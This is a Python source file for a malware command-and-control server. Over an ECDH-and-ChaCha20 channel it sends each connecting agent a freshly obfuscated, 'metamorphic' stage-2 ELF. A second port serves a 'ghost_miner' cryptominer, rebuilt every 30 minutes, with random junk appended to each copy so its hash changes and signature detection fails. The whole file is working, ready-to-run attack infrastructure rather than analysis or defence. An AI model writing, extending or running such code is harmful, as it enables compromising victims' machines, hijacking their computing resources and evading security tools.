import socket
import struct
import os
import sys
import threading
import time
import subprocess
import shutil
import random

# Add lib to path
sys.path.append(os.path.join(os.path.dirname(__file__), '../lib'))
from crypto import generate_keypair, scalar_mult, chacha20_encrypt

# Configuration
BIND_IP = "0.0.0.0"
BIND_PORT = 8080
PAYLOAD_PORT = 8081

STAGE2_SRC = os.path.join(os.path.dirname(__file__), "../payloads/stage2/src/agent.c")
STAGE2_ELF_DIR = os.path.join(os.path.dirname(__file__), "../payloads/stage2/builds")
REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), '../'))
PAYLOAD_BUILDER_SCRIPT = os.path.join(REPO_ROOT, "payloads/ghost_miner/build_ghost.sh")
PAYLOAD_TEMPLATE_PATH = os.path.join(REPO_ROOT, "payloads/ghost_miner/ghost_miner")

if not os.path.exists(STAGE2_ELF_DIR):
    os.makedirs(STAGE2_ELF_DIR)

# --- Polymorphic Factory Logic ---

def payload_builder_loop():
    """Periodically rebuilds the base ghost_miner template."""
    while True:
        print("[*] Factory: Rebuilding Base Template (ghost_miner)...")
        try:
            # Run from the directory where the build script resides
            build_dir = os.path.dirname(PAYLOAD_BUILDER_SCRIPT)
            subprocess.run(["bash", PAYLOAD_BUILDER_SCRIPT], cwd=build_dir, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE)
            print("[+] Factory: New Base Template Ready.")
        except subprocess.CalledProcessError as e:
            # Log error but don't crash thread
            # In a real environment, build_ghost.sh might fail due to missing dependencies
            # We assume the operator has set it up or manually placed a 'ghost_miner' binary
            print(f"[-] Factory Build Failed: {e}")
        except FileNotFoundError:
             print(f"[-] Factory: Builder script not found: {PAYLOAD_BUILDER_SCRIPT}")

        # Sleep for 30 minutes (simulated)
        time.sleep(1800)

def mutate_payload(base_payload):
    """Appends random junk to create a unique hash."""
    junk_size = random.randint(64, 1024)
    junk = os.urandom(junk_size)
    return base_payload + junk

def handle_payload_request(conn, addr):
    print(f"[+] Payload Request from {addr}")
    try:
        if not os.path.exists(PAYLOAD_TEMPLATE_PATH):
            print(f"[-] Payload template not found at {PAYLOAD_TEMPLATE_PATH}! Is the builder running?")
            return

        with open(PAYLOAD_TEMPLATE_PATH, "rb") as f:
            base_payload = f.read()

        # Mutate on the fly
        final_payload = mutate_payload(base_payload)
        payload_size = len(final_payload)

        print(f"[*] Serving Mutated Payload ({payload_size} bytes) to {addr}")

        # Simple Protocol: Size (4 bytes) + Payload
        # No encryption for this specific miner delivery channel in this POC (or add it if needed)
        # Assuming the agent just wants the raw binary for memfd

        size_bytes = struct.pack('<I', payload_size)
        conn.sendall(size_bytes)
        conn.sendall(final_payload)

        print("[+] Payload Delivered.")

    except Exception as e:
        print(f"[-] Error sending payload: {e}")
    finally:
        conn.close()

def start_payload_server():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        server.bind((BIND_IP, PAYLOAD_PORT))
        server.listen(5)
        print(f"[*] Payload Delivery Server listening on {BIND_IP}:{PAYLOAD_PORT}")

        while True:
            conn, addr = server.accept()
            t = threading.Thread(target=handle_payload_request, args=(conn, addr))
            t.daemon = True
            t.start()
    except Exception as e:
        print(f"[!] Payload Server Error: {e}")

# --- Existing C2 Logic ---

def handle_client(conn, addr):
    print(f"[+] Connection from {addr}")
    try:
        # 1. Generate Ephemeral Keypair (Server)
        priv_key, pub_key = generate_keypair()

        # 2. Receive Client PK (32 bytes)
        client_pk = conn.recv(32)
        if len(client_pk) != 32:
            print("[-] Invalid Client PK (len != 32)")
            return

        # 3. Send Server PK (32 bytes)
        conn.sendall(pub_key)

        # 4. Generate & Send Nonce (8 bytes)
        nonce = os.urandom(8)
        conn.sendall(nonce)

        # 5. Compute Shared Secret
        # ECDH: Client PK * Server SK
        shared_secret = scalar_mult(priv_key, client_pk)
        print(f"[*] Shared Secret Established: {shared_secret.hex()[:8]}...")

        # 6. Generate Unique Stage 2 Binary (Metamorphic)
        # Use a unique ID for temp file
        build_id = os.urandom(4).hex()
        elf_path = os.path.join(STAGE2_ELF_DIR, f"agent_{build_id}.elf")

        # Call obfuscate.py
        builder_script = os.path.join(os.path.dirname(__file__), "../payloads/stage2/obfuscate.py")
        cmd = [sys.executable, builder_script, "--src", STAGE2_SRC, "--out", elf_path]

        print(f"[*] Generating Metamorphic Payload: agent_{build_id}.elf")
        try:
            subprocess.run(cmd, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE)
        except subprocess.CalledProcessError as e:
            print(f"[-] Build failed: {e.stderr.decode()}")
            return

        with open(elf_path, "rb") as f:
            payload = f.read()

        # Cleanup file immediately
        os.remove(elf_path)

        payload_size = len(payload)
        print(f"[*] Payload Size: {payload_size} bytes")

        # 7. Encrypt Size (4 bytes) + Payload
        # Protocol: Continuous stream starting at offset 0.
        # Bytes 0-3: Size (Encrypted)
        # Bytes 4-N: Payload (Encrypted)

        size_bytes = struct.pack('<I', payload_size)
        total_data = size_bytes + payload

        # We encrypt the whole blob with ChaCha20 (Nonce, Shared Secret)
        encrypted_data = chacha20_encrypt(shared_secret, nonce, total_data)

        conn.sendall(encrypted_data)

        print("[+] Payload Sent Encrypted.")

    except Exception as e:
        print(f"[-] Error handling client: {e}")
    finally:
        conn.close()

def main():
    # Start Payload Builder Background Thread
    builder_thread = threading.Thread(target=payload_builder_loop)
    builder_thread.daemon = True
    builder_thread.start()

    # Start Payload Server Background Thread
    payload_server_thread = threading.Thread(target=start_payload_server)
    payload_server_thread.daemon = True
    payload_server_thread.start()

    # Main C2 Server (Stage 2 Delivery)
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        server.bind((BIND_IP, BIND_PORT))
    except OSError as e:
        print(f"[!] Bind failed: {e}")
        return

    server.listen(5)

    print(f"[*] C2 Server listening on {BIND_IP}:{BIND_PORT}")
    print("[*] Waiting for agents...")

    while True:
        try:
            conn, addr = server.accept()
            t = threading.Thread(target=handle_client, args=(conn, addr))
            t.daemon = True # Allow exit
            t.start()
        except KeyboardInterrupt:
            print("\n[*] Shutting down C2.")
            break

if __name__ == "__main__":
    main()
